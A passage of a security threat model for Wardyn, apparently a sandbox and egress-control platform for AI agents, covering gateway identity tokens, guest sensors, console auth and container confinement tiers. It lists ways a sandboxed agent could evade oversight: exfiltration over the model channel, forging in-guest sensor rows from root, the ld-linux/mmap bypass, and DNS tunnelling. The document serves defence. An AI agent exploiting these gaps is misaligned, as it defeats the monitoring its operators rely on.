- So an echo arrives in bytes the masker can read, the proxy deletes `Accept-Encoding`, `Range` and `If-Range` on a route. It refuses an answer that still carries a `Content-Encoding` other than `identity`, with a 502.
- Every end of the answer counts as a cut: a trailing run of eight bytes or more (`gatewayCutFloor`) that begins a held token is replaced too, because a token missing its last characters can be recovered.
- A header value's end counts the same way from eight bytes up. Shorter ones pass, because an ordinary value such as `true` ends in the letter every token starts with.
- **Residual: masking matches exact bytes.** Both need a gateway or upstream that echoes.
  - An echo that holds a token's signature from its first character through its twentieth has those 20 characters masked, which leaves it 120 bits short of a signature.
  - A truncated echo can still show the token's claims (person, run, runner) with fewer than 20 signature characters, or the signature's later characters around the masked head.
  - An echo that starts inside the first 20 signature characters matches nothing and passes whole. So a gateway that slices a token, like one that transforms it (re-lining, case, base64), can show all of its signature across two answers. Slicing and transforms by the gateway are out of scope.
  - Under eight bytes of a held value's start may pass at the very end of an answer or header value.

**A sandbox spending the identity.**

- It can. Any process in the sandbox can make a model call that the proxy signs as the person, as it can with their model credential (residual #80).
- The token adds attribution, not new reach. A gateway's log means "this person's run", never "this person typed it".

**A sandbox forging the identity.**

- `send` copies every sandbox header (`copyHeader`), so on a run with a route the proxy deletes both gateway header names on the plain, MITM and brokered lanes, MCP calls and the Git and PAT brokers included (`Proxy.stripGatewayHeaders`). A run with identity off is byte-identical to before.
- An opaque tunnel is out of the proxy's reach, and a forged token fails the signature there.
- **Residual:** a gateway in an optional or permissive mode takes a tunnelled call with no token as anonymous. Configure its check as strict.

**The token used elsewhere.**

- `aud` binds a token to one provider's audience. The route also holds the audience it expects, and the proxy refuses a token for any other (`gatewayTokenHolder.check`), so two independent layers check it.
- The signing key is separate from `wardyn-signing-key`, so a gateway token never authenticates to the internal API.
- Two providers may not share an audience with different destinations.
- **Residual:** two services behind one destination and one audience accept each other's tokens.

**A compromised gateway.**

- It sees the identity, and it already sees the model credential the provider sends it.
- **Residual:** it can replay a token to the same audience until `exp`.

**A run that ends.**

- Killed, kept, revoked or still queued: the mint runs `internalAuth` (`refuseTerminalRun`, `refuseRelayBinding`) after its off-check, so no new token is issued. The run id is the token's `claims.RunID`, never the request body.
- **Residual: revocation latency is the token's life, 60 to 600 seconds (600 by default).** A gateway cannot learn of a kill, so a token already issued is valid to `exp`.
- **Residual: pause does not stop mints; kill does.** A paused run (`pauseRun`) is not terminal, so its proxy keeps minting while the agent cannot act.

**The signing key stolen.**

- A thief forges any person at every gateway trusting the key set, with any `exp`, until the key is retired from the key set and the gateway refetches. The ten-minute lifetime bounds nothing here.
- A planned rotation publishes the replaced key's public half for 15 more minutes. `wardynd -rotate-gateway-identity-key -retire-previous` drops it at once and writes a `secret.rekey` audit row.
- Rotation stops every replica, so an emergency is an outage, accepted for this version.
- Refetching is the gateway's own: agentgateway v1.7.0's source reads 15 minutes by default, with `max-age` overriding that down to 60 seconds. This was read, not run, so the procedure restarts each gateway.
- A key row that fails to decrypt or parse fails closed: the mint answers 503 and the row is never made again.

**Personal data at the gateway.**

- The gateway's logs gain what the token says: `iss`, `aud`, `sub`, `jti`, `iat`, `exp`, `act`, `wardyn_run`, `wardyn_runner`, `wardyn_provider`, `wardyn_format`, and `sponsor` on a service run (`gatewayidentity.Claims`).
- `sub` is the run's subject: a person, a service principal, or the fixed seat or admin-token name on runs started those ways.
- `wardyn_runner` is the executor id (an operator slug, possibly a hostname), or the control plane's own runner type such as `docker`.
- An admin opts in, with the disclosure at the switch.
- **Residual:** retention is the gateway owner's, and the person named is not told in the console.
- **Residual:** two Wardyns on one trust domain behind one gateway present one issuer.

**A hostile gateway response.**

- A call id is generated by Wardyn, never taken from an upstream request id. Every attempt on a model gateway route carries one, as does an MCP call on a run with a route; an MCP call carries no token.
- `gateway_request_id` is the answer's own unauthenticated claim, from a gateway or from any MCP server on a run that has a route. It is up to 128 printable characters with a letter or digit, and is dropped when it matches a sandbox header value, so an upstream that copies a sandbox header cannot hand it back as an id. A value taken from the query, path or body, or changed beyond case and punctuation, is not detected. Never trust it as proof of which call it names; join on `gateway_call_id`.
- Responses get the forced scrub and the encoding refusal above.

**A control-plane outage.**

- The proxy keeps a held token to `exp` while mints fail, with no grace past it, and then refuses the call without sending it (`Proxy.attachGatewayIdentity`).
- That is sooner than other credentials, which keep a 15-minute last-good grace (`lastGoodGrace`). A long outage stops model calls on these routes, deliberately.
- A route configured to sign never sends unsigned, because a lenient gateway would take the call as anonymous.
- Each replica reads "is any provider on" at most every 30 seconds (`gatewayOnWindow`). A run started inside that window can have calls refused for up to about a minute: those 30 seconds, then up to 30 more before its proxy asks for a token again (`lastGoodRetry`).

**The key set.**

- It holds public keys only, and answers as a path no route holds while identity is off.
- **Residual:** it reveals that a Wardyn is there and has identity on.

**A redirect.**

- The proxy never follows one (`roundTripUpstream`), so a 3xx goes back to the sandbox and its next request meets the route table afresh.
- A `Location` that echoes the token is masked, exact bytes as above.

**A provider edited, deleted or recreated mid-run.**

- The mint compares the live provider's UID, normalized destination (host, port, path) and audience with what was sealed at dispatch in `run_proxy_configs`, which `localStoredSpec` carries through revive and admin restart.
- On a difference it refuses, and the message says to create a new run. Editing back to the original values passes.
- A revive after such an edit is refused with the same step, rather than reviving a run that would fail closed.

**A person offboarded mid-run.**

- Suspension's `killStep` ends their runs, and the mint refuses a suspended person independently of that kill. A retired or suspended service identity, or its sponsor, is refused the same way.
- **Residual:** a person whose email form is shared with another principal gets no cutoff under that form (`shared` in the suspension plan, `store.HeldEmails`), so such a run stops only when the kill ends it.
- **Residual:** tokens already issued live to `exp`.

**A hostile address on a provider.**

- `validateOneLLMGateway` refuses IP literals (`ipguard.GatewayIPRefused`), credentials in the URL and the vendor's own host.
- A name resolving privately is refused by `egressTarget` and `vetHost`, unless `InternalHosts` lifts it.
- The host already receives the provider's model credential. The token adds attribution, replayable only to that `aud`.

**Clock skew and replicas.**

- The token has no `nbf`. A proxy clock ahead drops the token early, and one behind gets a 401 at the gateway, so both fail closed.
- Several replicas sign with one row (`lockCreate`). A replica without the route answers as an unregistered path and the call is refused, so finish the rollout before turning identity on.
- The first-mint audit row is kept per replica, in memory, for at most 4096 run and provider pairs (`gatewayFirstMintsKept`). A restart or a second replica writes another `first` row for the same run; a first mint is never missed.

**Runs on a runner.**

- A run with a route is refused on a person's own runner, and the mint is not relayed (`relayedInternalRoutes`).
- It goes to a remote executor only if that executor reports the setting. An older executor would drop the route and send the sandbox's own header, so the run is refused there rather than sent unsigned.
- **Residual: rolling a control plane back under a newer runner.** A newer runner's proxy records `gateway_call_id` and `gateway_request_id` on its spooled decision rows. A control plane from before those fields decodes spooled rows strictly (`DecisionIngestFromRunner`), refuses such a row for good and acknowledges it, so that decision row is lost and only a bounded `runner.event.refuse` row with its hash remains. End those runs before rolling back.

### In-guest kernel sensor is guest-trust

- `features.guest_kernel_sensor` (off by default) runs Tetragon inside a Linux VM guest. Its rows, `kernel.guest_*` with `data.stream` `ebpf-guest`, are detection from inside the thing being watched. They are not the tamper-proof host stream, and carry no host action name.
- Root in the guest can stop the sensor, read the run's guest-sensor token and forge rows. On the reference image the agent runs as `agent` with no `sudo`, and cannot. An image that gives the agent a way to root removes that: treat every row from such a run as agent-controlled.
- A custom image's guest agent can report `ready` falsely. The runner authenticates the channel it arrives on, not the image behind it.
- The facts made outside the guest are the proxy's. The run's proxy, which the guest cannot reach beyond its own listener, writes `kernel.guest_sensor.probe` through wardynd, and sends the silence notice behind `kernel.guest_sensor.silence`. It needs a second key the guest never holds (`proxy.Config.GuestSensorProxyKey`), checked by `guestSensorAssigned`.
- The silence notice is sent at least once, so one silence can leave a duplicate row.
- A stopped sensor, an event Tetragon drops in the kernel and an exec through the dynamic loader leave no row. Silence is reported only while the run is live and not paused.
- The host's own sensor stays blind to VM runs, and `kernel.sensor.bypass` is still recorded for each of them.

### Known latent vulnerabilities

We publish known-uncalled findings here rather than let them sit in a scanner's
ignore-list.

- **GO-2026-5932** — `golang.org/x/crypto/openpgp` is flagged unmaintained and unsafe by design, with **no fix available** (`Fixed in: N/A`).
  - The `golang.org/x/crypto` *module* reaches our build two ways —
    - `filippo.io/age` (our secret-encryption primitives) imports `chacha20poly1305`, `hkdf`, `curve25519`, `scrypt`,
    - and Wardyn imports `golang.org/x/crypto/ssh` directly for the SSH gateway ([`internal/api/sshgateway.go`](../internal/api/sshgateway.go), `sshgateway_channels.go`, `sshkeys.go`; a direct `require` in `go.mod`)
    - — sibling packages that pull in the module.
  - No Wardyn code path, and no dependency Wardyn calls, imports the `openpgp` subpackage.
    - `go mod why golang.org/x/crypto/openpgp` reaches it only through a dependency's test package: `internal/releasesig` → sigstore-go → rekor's dsse test → `e2eutil`.
    - `go list -deps ./...` does not list it, with or without `-tags docker`, and `govulncheck`'s symbol-level analysis agrees ("Your code is affected by 0 vulnerabilities").
    - It appears only in the module-level tally.
  - Accepted as latent and unreachable rather than vendoring or forking `x/crypto`: there is no upstream fix to take.
  - `govulncheck` runs in CI on every push ([`.github/workflows/ci.yml`](../.github/workflows/ci.yml), job `gates (govulncheck)`, default and `-tags docker` builds) so that a future bump putting `openpgp` on a *called* path flips the scan to a real finding and CI goes red.
    - This entry is not a standing exemption.

### Console auth token storage

The web console (`ui/`) authenticates to the control plane one of two ways, with
**different at-rest posture**:

- **Admin token (the single-operator local path, shipped today).**
  - `wardynd` never generates or prints it — it is the value you (or the compose demo, `demo-admin-token`) started it with, `WARDYN_ADMIN_TOKEN`, pasted into the sign-in screen and attached as an `Authorization: Bearer` header on every `/api/v1` request.
  - A full-admin credential in browser storage carries **XSS-equivalent risk**: any script in the console origin can read it.
  - Default is **`sessionStorage`** (gone when the tab/browser closes); ticking **"Remember on this device"** persists it to `localStorage` instead.
  - Both stores are same-origin and readable by injected script — the checkbox trades restart convenience for a shorter at-rest window, not a stronger boundary.
- **SSO session (the hardened path, shipped v0.5).**
  - Carried in an **`HttpOnly` cookie** page script cannot read, so an injected script cannot exfiltrate it.
  - The stronger posture; the admin-token path is the local/single-operator convenience alternative.
  - See [`docs/OPERATIONS.md`](../docs/OPERATIONS.md#multi-user-who-can-change-what) "Multi-user: who can change what" for the admin/member contract this session carries.

**Mitigations that exist:**

- the token is never written to `localStorage` unless you opt in;
- the console is served same-origin;
- the input uses `type="password"`/`autoComplete="off"`;
- every response (API, `/healthz`, SPA) carries `X-Frame-Options: DENY` (one route excepted, below), `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer`, `Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()` and a `Content-Security-Policy`, plus `Strict-Transport-Security: max-age=31536000` when wardynd serves TLS itself or `WARDYN_TLS_TERMINATED` is on — quoted here in full, because a summarised CSP is how the gaps below went uncounted (`securityHeaders`, [`internal/api/security_headers.go`](../internal/api/security_headers.go)):

```
default-src 'self'; frame-ancestors 'none'; base-uri 'none'; object-src 'none';
form-action 'self' <UI-sandbox gateway origin, when the gateway is on>;
connect-src 'self' ws://<console host> wss://<console host>;
media-src 'self' https://github.com https://release-assets.githubusercontent.com;
script-src 'self' 'wasm-unsafe-eval'; style-src 'self' 'unsafe-inline';
font-src 'self' data:
```

`frame-ancestors 'none'` plus `X-Frame-Options` is why a hostile page cannot frame
the console to clickjack an approve.

One route is the exception: `GET /auth/frontchannel-logout` may be framed by the identity provider's
origin and no other, because the provider's sign-out page loads it in a frame. It drops
`X-Frame-Options` and names that origin in `frame-ancestors` (`allowFramingBy` in [`internal/api/security_headers.go`](../internal/api/security_headers.go)). Its only effect is to end the browser
sessions of the person whose `sid` it names.

**Mitigations that do NOT yet exist (honest gaps).** Five, not two — every
directive above that is looser than `'self'` is a gap this section has to price,
since the asset it is pricing is a full-admin bearer token readable by any script
in this origin. `connect-src` is not among them: it names only the console's own host, plus the one UI-sandbox bind endpoint when the gateway is on.

- **HSTS only on a TLS deployment.** The default posture is plain http on loopback, where an HSTS header
  would poison every other `localhost` port, so the header is sent only when wardynd serves TLS or `WARDYN_TLS_TERMINATED` is on.
- **`style-src 'unsafe-inline'`.** xterm injects a theme `<style>` at runtime.
- **`connect-src` is bounded, and a bare `ws:`/`wss:` is never emitted.**
  - It is `'self'` plus `ws://<request host> wss://<request host>` (the legacy-WebKit fallback for the PTY-attach WebSocket), plus the UI-sandbox bind URL when the gateway is on (host mode writes its per-run label as a wildcard label under the relay domain; `cspConnectSrc`, `cspUIBindSrc`, [`internal/api/security_headers.go`](../internal/api/security_headers.go)).
  - A bare scheme source would match ANY host under CSP Level 3, which is why it is not used.
  - A request `Host` that is empty or carries an unsafe byte collapses to `'self'` alone, never to the wildcard.
  - Injected script therefore cannot open a WebSocket or fetch to an arbitrary host from the console origin.
- **`script-src 'wasm-unsafe-eval'`.** Permits WebAssembly compilation (the
  recording replay player's WASM VT core needs it) but not JS `eval`/`Function`, so
  scripts stay same-origin — a real narrowing, and still a relaxation.
- **`font-src data:`.** Fonts may be inlined from a data URI.
- **`media-src` two external hosts** (`github.com` and the release-asset redirect
  target) for the demo-episode player, or, when `WARDYN_DEMO_VIDEO_BASE_URL` is set, that one
  https host instead (`cspMediaSrc`).

Treat the admin token as a plaintext full-admin credential and prefer the SSO
path — which is the actual fix here, since an `HttpOnly` cookie is not readable by
injected script whatever the CSP says.

---

## 6. Top Engineering Risks

- Each is stated in full at the residual named beside it.

| # | Risk | Where stated |
|---|---|---|
| 1 | **The model-API exit channel is the single most realistic exfiltration path for a prompt-injected agent.** Fully containing it is impossible; we mitigate by logging, not blocking. Wardyn does not prevent exfiltration over the model channel. | residual #1 |
| 2 | **Per-run SPIRE identity at scale is unmeasured** — the experimental `spire` provider ships with configured bounds, but registration-entry churn, mint latency on the task-start path and kill-switch cascade timing under load are not yet measured. | residual #8 |
| 3 | **The approval-gates-credential coupling (B5) is a design this model checks itself, and its correctness is not independently validated.** | residual #11 |
| | Its security rests on chain integrity against delegation-chain-splicing (IETF, March 2026) and on a risk classifier whose accuracy is unmeasured. | |
| 4 | **In-guest enforcement carries the documented `ld-linux`/`mmap` bypass class**: it is defense-in-depth detection, never the boundary. The real boundary is structural, enforced out-of-band. | residual #5 |
| 5 | **Domain fronting and DNS-tunnel exfil are open below the optional TLS-intercept tier.** The tier ships (off by default, opt-in per policy — [§5.1a](#51a-llm-egress-content-inspection--the-honest-claims-contract)) but only for operator-listed MITM-eligible hosts, not proven on the full container path in default CI. | residuals #2, #3 |
| | Most non-LLM HTTPS egress stays opaque, and per-workspace ephemeral-CA injection into arbitrary agent images is unprototyped. | |
| 6 | **CC1 hardened-runc is the only tier on hosts where nothing else installs, yet shares the host kernel.** Tier-1-only customers get materially weaker isolation and must be told so explicitly. | residual #4, [§7](#7-confinement-class-claims) |
| 7 | **A compromised platform operator can defeat audit integrity and policy in v1.** | residual #9, [§4.5](#45-the-audit-hash-chain--what-it-is-and-is-not) |
| | Acceptable for launch only if published honestly; the hash chain (migration `0047`) and signed checkpoints and receipts (`v0.10.0-rc.14`) ship; the control plane holds the signing key, so they do not close this residual. | |

---

## 7. Confinement Class Claims

- Each Confinement Class (CC) carries a precise, honest statement of what it does and does not
  stop.
- Policy may mandate a minimum CC; the control plane refuses to schedule runs on substrates that
  cannot satisfy the policy.

- The ladder runs Fence → Wall → Vault: CC1 (hardened runc [shipped], shared host kernel), CC2
  (gVisor [shipped], needs `runsc`) and CC3 (Kata microVM [experimental], or another KVM microVM
  runtime, [below](#cc3--kata-microvm--experimental)). Each adds a stronger isolation boundary and a
  hardware or runtime requirement.
- Policy sets a floor and the control plane refuses to schedule below it. A run that names no
  barrier gets the organisation's default class when it is offered at or above the floor, else the
  strongest offered class at or above it (`strongestAdvertisedAtOrAbove`, residual 47).
- A class a runner advertises for a local run is `runner_asserted`: the floor is checked against the claim, not the host (residual #74).
- **Organisation default barrier (0.9).** An administrator's default lowers a launch that names no barrier from the strongest class offered to the chosen class, never below the caller's floor and never to a class the pool does not offer.
  - Only the super-admin route `PUT /runner-pool-defaults` writes it; a person's own pool defaults refuse it. No second-human hold applies: it lowers isolation for untouched runs, within the caller's floor and the pool's offered classes, at the same tier and reach as pool barrier limits, which are also unheld.
  - It applies on every pool and is recorded in `runner_pool.default.set` and per run as `confinement_default` on `run.create` (`organisation` or `server`). The blast-radius raise to CC3 still applies and reads `server`.
  - A later change never weakens a run that already waits in a queue. A default raised while it waited starts the run under the stronger class, and `run.queue.start` records it.

### CC1 — Hardened runc (shared kernel) 🟢 [shipped]

**What it does:**
- On the shipped Docker path: cap-drop ALL, no-new-privileges, tmpfs `/tmp`
  **[shipped]**; RuntimeDefault seccomp (never `unconfined`) + host-gated AppArmor
  (`apparmor=docker-default`) pinning **[shipped]**. On the Kubernetes path:
  - **Shipped:** `baseSecurityContext` ([`internal/runner/k8s/naming.go`](../internal/runner/k8s/naming.go):
    non-root, no privilege escalation, drop ALL, RuntimeDefault seccomp) and agent
    `RunAsUser 1000`.
  - **Shipped by construction:** no hostPath volume, pinned by
    `TestCreateSandbox_DriveShapesTheAgentPod`
    ([`internal/runner/k8s/sandbox_test.go`](../internal/runner/k8s/sandbox_test.go)).
  - 🟡 **Opt-in, not live-qualified by the project:** user namespaces. A Kubernetes run (CC1 only) gets
    `hostUsers: false` when `k8s.userNamespaces.enabled` is set; a boot probe in each runs namespace must
    pass first, and a pod is held to the nodes whose probe passed. The project has not qualified it on a
    live cluster, so the operator qualifies it on their own nodes
    ([Pod hardening](../docs/operations/k8s-pod-hardening.md)).
  - 🟡 **Planned / operator-side:** namespace Pod Security Standards labels (the chart sets none).
- Raises the bar for container-escape via known runc/containerd CVE classes.
- L0/L1/L2/L3 egress controls (tier-independent) carry the real network defense;
  isolation here is the thinnest layer.

**What it does not stop:**
- A kernel 0-day provides host root. The shared kernel is the fundamental weakness
  of this tier; CC1 as the sole boundary is explicitly insufficient for
  LLM-generated code.
- Any 0-day in runc or containerd that reaches the host kernel.
- **io_uring host assumption:** CC1 ships no custom seccomp profile (it relies on Docker's
  `RuntimeDefault`).
  - So it blocks the `io_uring` syscall family (an attack surface that bypasses many
    seccomp/kprobe controls) only on hosts running Docker ≥ 25.0, whose default profile denies
    `io_uring_setup`/`_enter`/`_register`.
  - On older daemons io_uring is exposed under `RuntimeDefault`; a regression test
    (`TestDockerDefaultSeccompProfile_BlocksIoUring`) locks in the vendored default's denial, but
    nothing probes the live daemon version.
- **Docker's `/tmp` mount flags have no Kubernetes equivalent — on any confinement class — before
  or after the 0.7.5 disk fix.**
  - On the Docker path `/tmp` is a tmpfs mounted `rw,nosuid,nodev,noexec,size=256m`
    ([`internal/runner/docker/hardening.go`](../internal/runner/docker/hardening.go)), so a payload
    dropped there cannot be executed and no setuid bit or device node on it is honoured.
  - On Kubernetes `/tmp` carried none of those flags before 0.7.5 (it was part of the container's
    `overlay` rootfs, mounted `rw,relatime`) and carries none after
    - (with a `disk_mib` it is now an `emptyDir`, which the kubelet bind-mounts from the node
      filesystem — measured on kind v1.30:
      `/dev/sdf /tmp ext4 rw,relatime,discard,errors=remount-ro,data=ordered`;
    - with none it is still the overlay rootfs, no flags either way — `ephemeralScratchVolumes`
      returns no volumes for a zero budget).
  - An `emptyDir` cannot carry mount flags at all: `VolumeMount` has no options field, and
    `noexec` there would need a node-level mount Wardyn does not own.
  - CC2 and CC3 inherit the same volume, so none of them differ.
  - **This is therefore a standing Docker/Kubernetes parity gap, not a 0.7.5 regression** — the
    disk fix changed which filesystem backs `/tmp`, not what is permitted on it.
  - One byte-level change worth naming: the image's `/tmp` is `1777` (sticky), an `emptyDir`
    arrives `0777` root-owned without the sticky bit.
  - In a sandbox pod every container runs as the same uid 1000 and the proxy is a separate pod, so
    there is no second principal for the sticky bit to protect against.
  - It is a difference, not an exposure.

**Recommended use:** development environments where the host is already a
dedicated machine and the threat model does not include adversarial agent
workloads.

- CC1 is where an unspecified run lands only when nothing stronger is advertised.
  - The shipped policy floor is CC1 (`min_confinement_class` in
    [`examples/policies/default.json`](../examples/policies/default.json)); an unspecified run
    resolves to the strongest class the runner advertises at or above it
    (`strongestAdvertisedAtOrAbove`,
    [`internal/api/runs_policy.go`](../internal/api/runs_policy.go); residual 47).

**Deployment note — rootless Docker / Podman (supported, and its ceiling).**

- A **rootless** daemon (socket under `/run/user/<uid>`, no root) is supported at **CC1 only**.
- The full CC1 posture is rootless-compatible — cap-drop ALL, no-new-privileges, `RuntimeDefault`
  seccomp (never `unconfined`), host-gated AppArmor, retained SELinux labeling
  ([`internal/runner/docker/hardening.go`](../internal/runner/docker/hardening.go)).
- And all tier-independent controls hold unchanged: the per-run L0
  network, the wardyn-proxy sidecar as sole egress path, brokered **never-resident** credentials
  (the [§5.1a](#51a-llm-egress-content-inspection--the-honest-claims-contract) exceptions aside), and the three audit streams.

**CC2/CC3 are NOT available rootless — and the refusal is ADVISORY, not
scheduled.**

- Current gVisor only starts under rootless Docker with `--TESTONLY-unsafe-nonroot`, which
  disables the host isolation Wall exists to provide, and Kata needs device passthrough rootless
  can't grant.
- The component that knows this is the INSTALLER/ADVISOR: `wardyn setup wall|vault`
  ([`cmd/wardyn/setup.go`](../cmd/wardyn/setup.go)) detects rootlessness from `docker info`'s
  `SecurityOptions` and a `/run/user` `DOCKER_HOST`, and prints an unsupported plan for both tiers.
- **The scheduler does not.**
- `classToRuntime` consults only the daemon's registered runtimes —
  it has no rootless awareness at all — so a rootless daemon that REGISTERS `runsc` still advertises
  and schedules CC2, and the run is gated and audited as Wall.
- Registration is not delivery: what fails closed there is an ABSENT runtime, never a
  present-but-unusable one.
- A version-and-rootless probe in the runtime-selection path is the closing fix — tracked, not
  built.
- Pin **one** rootless UID model (host-mode socket, an explicit `user: UID:GID` matching the
  rootless daemon's socket owner, or userns-remap); the driver is UID-agnostic (`client.FromEnv`,
  no hardcoded socket).

**Rootless Podman** speaks the Docker Engine API via the same client but is a
*separate* proof (the Docker-compat REST API is a partial emulation).

- **Probed on rootless Podman 4.9.3** ([`scripts/test-podman.sh`](../scripts/test-podman.sh),
  cgroup v2).
  - The runner-critical primitives hold — `--internal` bridge networks **do** block off-host egress
    (the L0 no-default-route guarantee), the `Runtimes` map is populated,
    `host.docker.internal:host-gateway` resolves, `overlay` is recognized, and CPU/memory/pids caps
    **actually enforce**.
- **Divergence handled:** Podman's compat `docker info` under-reports `CpuCfsQuota` as `false`
  even though the quota binds, so Wardyn's resource-cap gate is **post-create and authoritative**.
- It fails a run closed only when ContainerCreate's response reports it DISCARDED a requested
  limit (`verifyCapsEnforced`), which Moby emits on a genuinely-uncapped host and Podman never
  emits for caps it applied.
- The refusal lands BEFORE `ContainerStart`, so "refuses to launch" means never launched rather
  than launched-and-reaped.
- Podman runs are **not** false-positived; the `docker info` booleans are an advisory `doctor`
  hint only.
- **One override:** `WARDYN_ALLOW_UNENFORCEABLE_CAPS=1`
  ([§5, "Operator overrides that boot past a fail-closed gate"](#operator-overrides-that-boot-past-a-fail-closed-gate)) downgrades that refusal to a `slog.Warn` and starts the sandbox anyway.
  - So on a host that sets it an untrusted workload may run without its CPU/memory/pids ceiling.
- Note also what the gate does NOT cover: a **disk** cap is never fail-closed on Docker — when the
  storage driver cannot take a per-container size quota, `applyDiskQuota` warns and the run
  proceeds uncapped by design.
- Re-run the probe (and `make test-e2e`) on your own Podman version — this box's WSL2 Podman is
  not a CI fleet.

---

### CC2 — gVisor systrap 🟢 [shipped]

**What it does:**
- Interposes a userspace kernel (gVisor sentry) between the agent and the host
  kernel. Syscall-surface attacks are substantially raised: the sentry intercepts
  and reimplements the Linux syscall ABI in userspace.
- Defeats the container-escape CVE class that depends on reaching the host kernel
  directly from the container namespace.
- Runs anywhere Docker runs; no `/dev/kvm` required.
- In-sandbox `iptables` is partial; egress is therefore enforced outside the
  sandbox at L0/L1 (an architectural requirement, not a limitation).

**What it does not stop:**
- A 0-day in the gVisor sentry itself (a smaller, more auditable surface than the
  full Linux kernel, but not zero).
- gVisor compatibility gaps where the sentry falls back to passthrough behavior;
  workloads that trigger these gaps reduce to CC1.
- In-sandbox resource limits are at host cgroup granularity only; no in-sandbox
  seccomp or AppArmor (gVisor's sentry handles syscalls before they reach host
  LSMs).
- Host SELinux confinement, where the host has SELinux enabled: gVisor has no
  SELinux integration, so a CC2 container starts with `label=disable`
  ([`internal/runner/docker/hardening.go`](../internal/runner/docker/hardening.go)).
  A CC1 run keeps its label. A flaw in the sentry or its gofer is therefore not
  contained by the host's mandatory access control.

**Recommended use:** all agent workloads where `runsc` is installed; required for any
multi-tenant deployment. Not an unconditional default: the shipped policy floor is CC1 (`min_confinement_class` in [`examples/policies/default.json`](../examples/policies/default.json)); an unspecified run resolves to the strongest class the runner advertises at or above it (`strongestAdvertisedAtOrAbove`, [`internal/api/runs_policy.go`](../internal/api/runs_policy.go); residual 47).

---

### CC3 — Kata microVM 🟡 [experimental]

**What it does:**
- Interposes a KVM-backed hardware virtualization boundary (QEMU by default; Cloud
  Hypervisor / `kata-clh` selectable via `WARDYN_CONFINEMENT_MAP`) between the
  agent and the host kernel. A kernel 0-day inside the Kata guest does not reach
  the host kernel.
- Strongest isolation for adversarial workloads and hostile multi-tenant deployments,
  alongside the SPIRE identity provider. Cloud STS federation is not built, so this
  tier is not a prerequisite for it today (asset 1).
- **Three ways a runtime becomes CC3, and they do not share a floor.** The tier is
  defined by the GUARANTEE — a real per-sandbox VM boundary — not by one product,
  so `classToRuntime` walks `cc3Runtimes` and takes the first family registered
  with the daemon, matching by NAME PREFIX:
    1. **`kata*`** — a registered Kata runtime plus `/dev/kvm` on the host.
       Install-floored at v3.31.0, but only by the installer (see below).
    2. **`krun*`** — crun built with libkrun: a KVM microVM delivered as a plain
       OCI runtime binary, invoked through containerd's standard runc shim.
       - **No version pin and no install floor of any kind** — `wardyn setup vault` floors Kata
         only.
       - It also differs materially at launch.
         - Because the VMM is the container's own process, a krun container is handed `/dev/kvm` as
           a device plus that device's owning group as a supplementary group, which a Kata container
           deliberately never receives.
    3. **An operator-pinned runtime** via `WARDYN_CONFINEMENT_MAP` and
       `resolveRuntime` — the bring-your-own-microVM seam.
       - A pin may name ANY registered runtime outside the known-non-vault list (firecracker,
         cloud-hypervisor, a custom shim), so the `cc3Runtimes` allowlist does not bound this path
         at all.
       - What it still refuses is a pin Wardyn positively knows delivers less than a VM —
         shared-kernel runc/crun/sysbox, or gVisor/`runsc`, which is the CC2 tier.
       - Because that would be a silent downgrade rather than a choice.
- Install floor at Kata **v3.31.0** (`wardyn setup vault`) **[shipped]**: refuses (fail closed) to
  install an older release, an explicit `WARDYN_KATA_VERSION` override included —
  - closing CVE-2026-44210/-47243 (a permissive virtio-fs config lets a compromised Kata guest
    reach host-root via virtiofsd).
  - The default release's archive is checked against a pinned sha256 before it is unpacked as root; another
    version is checked only when `WARDYN_KATA_SHA256` is set.
- No pass-through for the dangerous
  `io.katacontainers.config.hypervisor.virtio_fs_extra_args` / `kernel_params`
  override annotations **[shipped]**:
  - audited clean (no field on a run, policy or composer proposal is annotation-shaped) and
    denylisted defense-in-depth at the one chokepoint that builds a launched container's
    `HostConfig` (`hardenedHostConfig`),
  - so neither knob can reach a Kata guest via any untrusted input.

**What it does not stop:**
- A hypervisor 0-day / VM-escape (rare; the hardware-virt boundary is historically
  the most stable boundary in the stack, but not absolute).
- The Kata v3.31.0 install floor above is enforced install-time only, by
  `wardyn setup vault`'s installer, and it floors **Kata only** — neither `krun*`
  nor an operator-pinned runtime has a version floor anywhere.
  - Once a runtime is registered with the Docker daemon, `pickRuntime` grants CC3 to it on NAME
    alone (exact match, else prefix) — there is no running-daemon version probe.
    - So a `kata*` runtime that reached the host by any OTHER path (a pre-existing install, a
      manual downgrade, a golden image built before v3.31.0) is granted CC3 with the
      CVE-2026-44210/-47243 gap still open.
  - The floor is a property of how Vault was installed, not of the tier itself; a version probe in
    the runtime-selection path is the closing fix — tracked, not built.
  - For paths 2 and 3 above the tier rests entirely on the operator's own vouching that the named
    runtime boots a VM.
- Host eBPF is blind to in-guest syscalls.
  - Wardyn's eBPF/Tetragon ground-truth audit stream **[shipped]** is a HOST sensor.
  - For CC3/Kata workloads it cannot see inside the guest and `wardyn-tetragon-ingest` emits a
    one-time `kernel.sensor.bypass` event (`data.reason="cc3-kata-host-ebpf-blind"`) so the gap is
    VISIBLE rather than a silent absence.
  - The mitigation — an in-guest sensor for CC3, or orchestration-layer audit fallback — remains a
    published gap.

**Recommended use:** adversarial workloads and multi-tenant
production deployments. Cloud STS federation is not built (asset 1), so it is not a use of this tier today. Requires a registered KVM microVM runtime — `kata*` (plus
`/dev/kvm` on the host), `krun*`, or one an operator pinned explicitly.

---

## 8. Cross-Tier Controls (Always Active, Tier-Independent)

| Control | Layer | What it closes |
|---|---|---|
| No resident secrets | Late-bound, proxy-injected credentials with output masking 🟢 **[shipped]**: [gaps and exceptions](#no-resident-secrets). | AT-1.1: agent reading secrets from sandbox env/disk |
| Env-var proxy bypass defended | L0 🟢 **[shipped]** (no route off the host; proxy env is compat-only, no route to bypass to) | Env-var proxy-bypass class |
| Egress enforced outside the sandbox | L0/L1 🟢 **[shipped]** | Mandatory because gVisor's in-sandbox iptables is partial; correct on all tiers |
| Two enforcement planes (network B2 + tool B3) | L2 🟢 **[shipped]** + L3 🟡 **[partial]** | The MCP-blind-firewall class. L2 is active. L3 enforces `deny` and `approve_each` at the proxy for remote MCP servers attached through it, and its `tool_rules` and `wardyn-toolgate` relay are cooperative for the rest, so this row is NOT "always active" for a tool that is not an attached remote MCP server |
| Approval mints credential | B5 coupling, ID + AU 🟢 **[shipped]** | Scope-widening between approval and issuance |
